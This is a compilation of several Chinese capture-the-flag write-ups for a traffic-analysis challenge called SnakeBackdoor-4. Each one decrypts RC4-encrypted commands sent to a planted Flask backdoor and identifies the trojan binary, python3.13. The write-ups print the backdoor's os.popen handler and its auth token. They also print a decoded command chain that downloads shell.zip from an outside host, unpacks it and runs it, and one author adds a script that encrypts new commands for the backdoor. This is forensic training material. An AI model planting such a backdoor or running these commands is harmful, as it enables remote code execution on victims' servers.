---
赛事: 第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）
年份: 2025
阶段: 初赛（2025-12-28 线上）
题目: SnakeBackdoor-4
方向: 流量分析
来源: chuzoux.top https://chuzoux.top/posts/2025-ccb-ciscn-quals/；cnblogs / Havoc https://www.cnblogs.com/Havoc/articles/19422254；sunnyhmz.top（VMw@r3） https://sunnyhmz.top/archives/great-wall-cup-preliminary-writeup；aristore.top https://aristore.top/posts/CISCN2025Quals/；luoy.ing（落樱） https://luoy.ing/posts/ciscn-s19-quals-writeup/；blog.moling.ink（墨凌） https://blog.moling.ink/articles/2025-ccb-ciscn/
抓取时间: 2026-12-13
完整度: 完整
---

# SnakeBackdoor-4 流量分析 Writeup

## 题面

> 攻击者上传了一个二进制后门，请写出木马进程执行的本体文件的名称，结果提交形式：flag{xxxxx}，仅写文件名不加路径

## 公开题解

### 来源：chuzoux.top

> 原文：https://chuzoux.top/posts/2025-ccb-ciscn-quals/

### SnakeBackdoor-4 | 847[#](#snakebackdoor-4--847)

> 攻击者上传了一个二进制后门，请写出**木马进程执行的本体文件**的名称，结果提交形式：flag{xxxxx}，仅写文件名不加路径

#### 第一步：根据**SnakeBackdoor-3**中分析的后门代码[#](#第一步根据snakebackdoor-3中分析的后门代码)

```
1global exc_class2global code3import os,binascii4exc_class, code = app._get_exc_class_and_code(404)5RC4_SECRET = b'v1p3r_5tr1k3_k3y'6def rc4_crypt(data: bytes, key: bytes) -> bytes:7  S = list(range(256))8  j = 09  for i in range(256):10    j = (j + S[i] + key[i % len(key)]) % 25611    S[i], S[j] = S[j], S[i]12  i = j = 013  res = bytearray()14  for char in data:15    i = (i + 1) % 25616    j = (j + S[i]) % 25617    S[i], S[j] = S[j], S[i]18    res.append(char ^ S[(S[i] + S[j]) % 256])19  return bytes(res)20def backdoor_handler():21  if request.headers.get('X-Token-Auth') != '3011aa21232beb7504432bfa90d32779':22    return "Error"23  enc_hex_cmd = request.form.get('data')24  if not enc_hex_cmd:25    return ""26  try:27    enc_cmd = binascii.unhexlify(enc_hex_cmd)28    cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')29    output_bytes = getattr(os, 'popen')(cmd).read().encode('utf-8', errors='ignore')30    enc_output = rc4_crypt(output_bytes, RC4_SECRET)31    return binascii.hexlify(enc_output).decode()32  except:33    return "Error"34app.error_handler_spec[None][code][exc_class]=lambda error: backdoor_handler()
```

#### 第二步：找到相关攻击数据包[#](#第二步找到相关攻击数据包)

我们发现当http协议头中`X-Token-Auth=3011aa21232beb7504432bfa90d32779`时 才能使用后门
于是我们筛选包含`X-Token-Auth=3011aa21232beb7504432bfa90d32779`的数据包

![image](https://chuzoux.top/_astro/2025-CCB-CISCN-Quals-8.BrI1aFAv.png)

我们发现了多个相关的数据包 其data内容分别是

Terminal window

```
1Form item: "data" = "a6bc"2Form item: "data" = "a3ab330fb285"3Form item: "data" = "acad614ef3d82c8445d275713899f04d0d3819fc3726cf57634b189e0e95cc1f93e57656105246251f453a8396a43a6534"4Form item: "data" = "bab6694ba3c938e64b8d257b7cccee460f6347f4363ed21c300c099f129b99028eb57408024e1c32061a"5Form item: "data" = "a2ae330da7846599188b26257a88f10b50790cb47e6a97177e1053c351"6Form item: "data" = "acb07e4db7c93ece4bcc37246687ae0649614caa3430ce4b"7Form item: "data" = "e0ac7e52fc996cc2038c2d7a3899ed"
```

#### 第三步：对数据包中data进行解密[#](#第三步对数据包中data进行解密)

根据攻击脚本 我们编写data解码程序

```
1import binascii2import sys3
4RC4_SECRET = b'v1p3r_5tr1k3_k3y'5
6def rc4_crypt(data: bytes, key: bytes) -> bytes:7    S = list(range(256))8    j = 09    for i in range(256):10        j = (j + S[i] + key[i % len(key)]) % 25611        S[i], S[j] = S[j], S[i]12    i = j = 013    res = bytearray()14    for char in data:15        i = (i + 1) % 25616        j = (j + S[i]) % 25617        S[i], S[j] = S[j], S[i]18        res.append(char ^ S[(S[i] + S[j]) % 256])19    return bytes(res)20
21def safe_decryptor():22    while True:23        print("\n请输入要解密的字符串:")24        hex_input = input("> ").strip()25        if not hex_input:26            continue27        cipher_bytes = binascii.unhexlify(hex_input)28        decrypted_bytes = rc4_crypt(cipher_bytes, RC4_SECRET)29        plaintext = decrypted_bytes.decode('utf-8')30        print("-" * 20 + " 解密结果" + "-" * 20)31        print(f"\033[1;32m{plaintext}\033[0m")32        print("-" * 60)33
34if __name__ == "__main__":35    safe_decryptor()
```

将data数据依次解码得到所有的命令

Terminal window

```
1id2ls -al3curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip4unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip5mv /tmp/shell /tmp/python3.136chmod +x /tmp/python3.137/tmp/python3.13
```

#### 第四步：分析执行代码内容 找到木马文件[#](#第四步分析执行代码内容-找到木马文件)

依次的作用为

1. `id`查看所在用户权限
2. `ls -al` 确认目录环境
3. `curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip`下载木马文件 输出到`/tmp/123.zip`
4. `unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip`使用密码`nf2jd092jd01`将`123.zip`解压出来
5. `mv /tmp/shell /tmp/python3.13` 将`shell`文件重命名为`python3.13`伪装成python文件 藏在/tmp目录下
6. `chmod +x /tmp/python3.13` 给予`python3.13`文件权限
7. `/tmp/python3.13` 运行伪装成`python3.13`的木马文件

得出**木马进程执行的本体文件**

`flag{python3.13}`

---

### 来源：cnblogs / Havoc

> 原文：https://www.cnblogs.com/Havoc/articles/19422254

## *SnakeBackdoor-4*

> 攻击者上传了一个二进制后门，请写出木马进程执行的本体文件的名称，结果提交形式：flag{xxxxx}，仅写文件名不加路径

知道rc4的密钥了，在流量包中找到了命令执行的包，发现是data=密文,筛选出data关键词，逐个解密一下
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107204302025-1214073658.png)
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107204330403-1331708899.png)

```
acad614ef3d82c8445d275713899f04d0d3819fc3726cf57634b189e0e95cc1f93e57656105246251f453a8396a43a6534  ➟ curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip
bab6694ba3c938e64b8d257b7cccee460f6347f4363ed21c300c099f129b99028eb57408024e1c32061a  ➟  unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip
a2ae330da7846599188b26257a88f10b50790cb47e6a97177e1053c351  ➟  mv /tmp/shell /tmp/python3.13
acb07e4db7c93ece4bcc37246687ae0649614caa3430ce4b   ➟   chmod +x /tmp/python3.13
e0ac7e52fc996cc2038c2d7a3899ed  ➟  /tmp/python3.13
```

最后锁定文件名为`python3.13`

```
flag{python3.13}
```

> **结语：**
> 希望各位多多批评指正，我还要多练啊，这题不简单啊，哭死(;´༎ຶД༎ຶ`)

posted @
2026-01-07 20:57 
[Havocsec](https://www.cnblogs.com/Havoc) 
阅读(151) 
评论(0) 
 
[收藏](javascript:void(0)) 
[举报](https://report.cnblogs.com?targetLink=https%3A%2F%2Fwww.cnblogs.com%2FHavoc%2Farticles%2F19422254&targetId=19422254&targetType=0)

### 来源：sunnyhmz.top（VMw@r3）

> 原文：https://sunnyhmz.top/archives/great-wall-cup-preliminary-writeup

## SnakeBackdoor-4

利用上一问得到的加密脚本，写出解密脚本：

```python
import binascii

RC4_SECRET = b'v1p3r_5tr1k3_k3y'

def rc4_crypt(data: bytes, key: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    res = bytearray()
    for char in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        res.append(char ^ S[(S[i] + S[j]) % 256])
    return bytes(res)

def decrypt_response(enc_hex_response: str) -> str:
    enc_response = binascii.unhexlify(enc_hex_response)
    decrypted = rc4_crypt(enc_response, RC4_SECRET)
    return decrypted.decode('utf-8', errors='ignore')

def encrypt_command(command: str) -> str:
    cmd_bytes = command.encode('utf-8')
    enc_cmd = rc4_crypt(cmd_bytes, RC4_SECRET)
    return binascii.hexlify(enc_cmd).decode()

if __name__ == '__main__':
    import sys

    if len(sys.argv) < 2:
        print("Usage:")
        print("  解密响应: python rc4_decrypt.py -d <hex_data>")
        print("  加密命令: python rc4_decrypt.py -e <command>")
        print("\n示例:")
        print("  python rc4_decrypt.py -d 48656c6c6f20576f726c64")
        print("  python rc4_decrypt.py -e 'ls -la'")
        sys.exit(1)

    mode = sys.argv[1]

    if mode == '-d' and len(sys.argv) >= 3:
        enc_hex = sys.argv[2]
        try:
            decrypted = decrypt_response(enc_hex)
            print(f"[+] 解密结果: {decrypted}")
        except Exception as e:
            print(f"[!] 解密失败: {e}")

    elif mode == '-e' and len(sys.argv) >= 3:
        command = sys.argv[2]
        try:
            enc_hex = encrypt_command(command)
            print(f"[+] 加密结果: {enc_hex}")
            print(f"[+] 完整请求:")
            print(f"    X-Token-Auth: 3011aa21232beb7504432bfa90d32779")
            print(f"    data={enc_hex}")
        except Exception as e:
            print(f"[!] 加密失败: {e}")

    else:
        print("[!] 错误的参数")
        print("Usage:")
        print("  解密响应: python rc4_decrypt.py -d <hex_data>")
        print("  加密命令: python rc4_decrypt.py -e <command>")
```

在tcp流1807发现攻击者上传了文件`shell.zip`, 下载下来解压发现shell ELF文件，尝试直接提交发现失败，继续看看；

流1813POST的data参数解密后是：`unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip`得到文件密码，同时发现文件被移动到`/tmp`，继续看；

流1817解密得到结果：`mv /tmp/shell /tmp/python3.13`，`shell`文件被重命名为`python3.13`，流1825直接`chmod +x /tmp/python3.13`；流1826`/tmp/python3.13`可以确定`shell`木马文件被重命名为`python3.13`。

![长城杯初赛 Write Up图5.png](https://sunnyhmz.top/upload/%E9%95%BF%E5%9F%8E%E6%9D%AF%E5%88%9D%E8%B5%9B%20Write%20Up%E5%9B%BE5.png)

### 来源：aristore.top

> 原文：https://aristore.top/posts/CISCN2025Quals/

## SnakeBackdoor-4

### Challenge

> 攻击者上传了一个二进制后门，请写出木马进程执行的本体文件的名称，结果提交形式：flag{xxxxx}，仅写文件名不加路径

### Solution

根据上面后门指定了 `X-Token-Auth`，直接搜索 `3011aa21232beb7504432bfa90d32779`

后门用的加密算法是rc4，这是个对称密码，直接在原脚本的基础上改改就能得到解密脚本了：

python

```
1import binascii2 3RC4_SECRET = b'v1p3r_5tr1k3_k3y'4def rc4_crypt(data: bytes, key: bytes) -> bytes:5        S = list(range(256))6        j = 07        for i in range(256):8                j = (j + S[i] + key[i % len(key)]) % 2569                S[i], S[j] = S[j], S[i]10        i = j = 011        res = bytearray()12        for char in data:13                i = (i + 1) % 25614                j = (j + S[i]) % 25615                S[i], S[j] = S[j], S[i]16                res.append(char ^ S[(S[i] + S[j]) % 256])17        return bytes(res)18 19def decrypt(enc_hex_cmd):20    enc_cmd = binascii.unhexlify(enc_hex_cmd)21    cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')22    print(cmd) 23 24enc = ["a6bc",25       "bab1771fe3c167d904976a6971c1ba420d2151ab686ad6587751128712c88b46cbb73456445438",26       "a3ab330fb285",27       "bbb76743bfc926806187313e6edaf3074f245be4272bdf0a7f4c09d210d4d902c3e56f09094b120c0a092b8395aa713f7e718a69f5ae21c064256dc241a6b724a9aea3b216203e5a10f10eb13dd1edd3624db3f5654c99ff4765bb03a3a2146e29e2d2da1e573b22c81b0c52cfab219eccc668859e3bd14eab1aefc4ca669b52ea8226e7ef0c3c4cfc1b21d020c27df0a3c971ddf8fd045cf3f48bc8d7cee145c35da234effb63f0ef6c5ef1b4d17a70f304e97a24673b19854a68b986e4b09ba100994c8458ee27512ae609837ea44298e9807c3bb6425595741cee0dbfff85595cbc40a6ac4aee97d90dca171b19f76029b327b04f5533f3b88fe396d51235a1de8905931f13f9d60ebedd2ed372cc09951426dd495c5dbda222ea8830d99f1fb4c697d3e86ccab948282df14b99156b90904ac8dbe9fae55b52ef408ebe703884216be721280208e0e0082482add6b32472dd3b6eb5f931eec8d0d349a6c4f76482bc24b2db10b4",28       "acad614ef3d82c8445d275713899f04d0d3819fc3726cf57634b189e0e95cc1f93e57656105246251f453a8396a43a6534",29       "",30       "bab6694ba3c938e64b8d257b7cccee460f6347f4363ed21c300c099f129b99028eb57408024e1c32061a",31       "8eaa704aba9f708c4bc36c3d7bd8f14e0f3a0dbe6e6ef558304a13940edac21f8da261191f095f38401963d4c9e6602c64649f69fb846592337d3f9533",32       "a2ae330da7846599188b26257a88f10b50790cb47e6a97177e1053c351",33       "",34       "acb07e4db7c93ece4bcc37246687ae0649614caa3430ce4b",35       "",36       "e0ac7e52fc996cc2038c2d7a3899ed",37       ""]38for e in enc:39    decrypt(e)
```

解出的结果是：

bash

```
1id2uid=0(root) gid=0(root) groups=0(root)3 4ls -al5total 366drwxr-xr-x  5 root root  4096 Dec 20 13:55 .7drwxrwxrwt 18 root root 12288 Dec 21 00:00 ..8-rw-r--r--  1 root root  2284 Dec 20 13:55 app.py9-rw-r--r--  1 root root    11 Dec 20 13:55 requirements.txt10drwxr-xr-x  2 root root  4096 Dec 20 13:55 static11drwxr-xr-x  2 root root  4096 Dec 20 13:55 templates12drwxr-xr-x  5 root root  4096 Dec 20 13:55 venv13 14curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip15 16unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip17Archive:  /tmp/123.zip18  inflating: /tmp/shell19 20mv /tmp/shell /tmp/python3.1321 22chmod +x /tmp/python3.1323 24/tmp/python3.13
```

### FLAG

flag

```
🚩flag{python3.13}
```

### 来源：luoy.ing（落樱）

> 原文：https://luoy.ing/posts/ciscn-s19-quals-writeup/

## [流量分析] SnakeBackdoor-4

追着分析所有 `urlencoded-form.key == "data"` 流量：

![Screenshot-20251228172553](https://luoy.ing/assets/BC7dp4tE_27CFzs.webp)

```
import binascii

RC4_SECRET = b'v1p3r_5tr1k3_k3y'

def rc4_crypt(data: bytes, key: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    res = bytearray()
    for char in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        res.append(char ^ S[(S[i] + S[j]) % 256])
    return bytes(res)

def decrypt_command(enc_hex_cmd: str) -> str:
    enc_cmd = binascii.unhexlify(enc_hex_cmd)
    cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')
    print(cmd)

decrypt_command('acad614ef3d82c8445d275713899f04d0d3819fc3726cf57634b189e0e95cc1f93e57656105246251f453a8396a43a6534')
decrypt_command('bab6694ba3c938e64b8d257b7cccee460f6347f4363ed21c300c099f129b99028eb57408024e1c32061a')
decrypt_command('a2ae330da7846599188b26257a88f10b50790cb47e6a97177e1053c351')
decrypt_command('acb07e4db7c93ece4bcc37246687ae0649614caa3430ce4b')
decrypt_command('e0ac7e52fc996cc2038c2d7a3899ed')
```

```
curl 192.168.1.201:8080/shell.zip -o /tmp/123.zip
unzip -P nf2jd092jd01 -d /tmp /tmp/123.zip
mv /tmp/shell
```

### 来源：blog.moling.ink（墨凌）

> 原文：https://blog.moling.ink/articles/2025-ccb-ciscn/

### SnakeBackdoor-4

跟到攻击者将 `shell` 重命名为了 `python3.13`

![image](https://blog.moling.ink/articles/2025-ccb-ciscn/2025-ccb-ciscn_13.png)

